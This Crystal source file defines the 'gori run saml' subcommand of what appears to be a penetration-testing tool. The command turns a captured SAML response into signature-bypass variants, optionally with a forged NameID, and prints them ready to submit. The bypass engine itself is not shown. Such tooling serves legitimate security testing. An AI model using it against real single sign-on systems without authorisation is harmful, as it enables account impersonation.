# `gori run saml` — signature-bypass variants of a captured SAML response.
module Gori
  module CLI
    module Run
      # Store-free, like `gori run jwt`: a pure transform over the value it is handed. MCP
      # `saml_attacks` drives the same engine from a captured flow.
      @[Subcommand("saml", help: [
        {"saml [<response>]", "Generate signature-bypass variants of a SAML response"},
      ])]
      private def self.cmd_saml(args : Array(String)) : Nil
        attack = nil.as(String?)
        name_id = nil.as(String?)
        xml = false
        format = :text
        positional = parse_args(args, "gori run saml") do |p|
          p.banner = "Usage: gori run saml [<response>] [options]\n\n" \
                     "Generate signature-bypass variants of a SAML response sent by the HTTP-POST binding.\n" \
                     "<response> is the SAMLResponse value, its XML, a form body or a whole raw request,\n" \
                     "read from STDIN when not given. Without --attack it lists the variants and says\n" \
                     "which ones fit this response."
          p.on("--attack=NAME", "Print this variant as a URL-encoded SAMLResponse value, ready for a form body") { |v| attack = v }
          p.on("--name-id=VALUE", "The user to name in the forged assertion (default: keep the original)") { |v| name_id = v }
          p.on("--xml", "With --attack, print the XML instead of the encoded value") { xml = true }
          format_flag(p, [:text, :json], "Output: text (default) | json") { |f| format = f }
        end
        abort "gori run saml: --xml needs --attack" if xml && attack.nil?
        abort "gori run saml: too many arguments (one response)" if positional.size > 1
        input = positional.first?
        input ||= read_stdin_fallback(STDIN, "gori run saml", "response") if !STDIN.tty?
        abort "gori run saml: no response — pass it as an argument or pipe it on STDIN" if input.nil? || input.blank?
        document = Saml.locate_response(input) ||
                   abort("gori run saml: no SAMLResponse of the HTTP-POST binding found (the Redirect binding signs the URL, not the XML)")
        attacks = begin
          Saml.attacks(document, name_id)
        rescue ex : Gori::Error
          abort "gori run saml: #{ex.message}"
        end
        if name = attack
          emit_saml_attack(attacks, name, xml, format)
        elsif format == :json
          puts Saml.attacks_json(attacks)
        else
          attacks.each do |a|
            puts "#{a.xml ? "  " : "- "}#{a.name.ljust(24)}#{CLI::Output.term_safe(a.note)}"
          end
        end
      end

      private def self.emit_saml_attack(attacks : Array(Saml::Attack), name : String, xml : Bool, format : Symbol) : Nil
        found = attacks.find { |a| a.name == name } ||
                abort("gori run saml: unknown attack #{name.inspect} (one of: #{Saml::ATTACK_NAMES.join(", ")})")
        document = found.xml || abort("gori run saml: #{name} does not fit this response: #{CLI::Output.term_safe(found.note)}")
        value = Saml.encode_value(document, :post)
        if format == :json
          puts({name: found.name, note: found.note, xml: document, value: value}.to_json)
        else
          # Sanitized for a terminal only: a file is what the operator edits and encodes again, and
          # one changed byte breaks the signature.
          puts(!xml ? value : STDOUT.tty? ? CLI::Output.term_safe_multiline(document) : document)
        end
      end
    end
  end
end
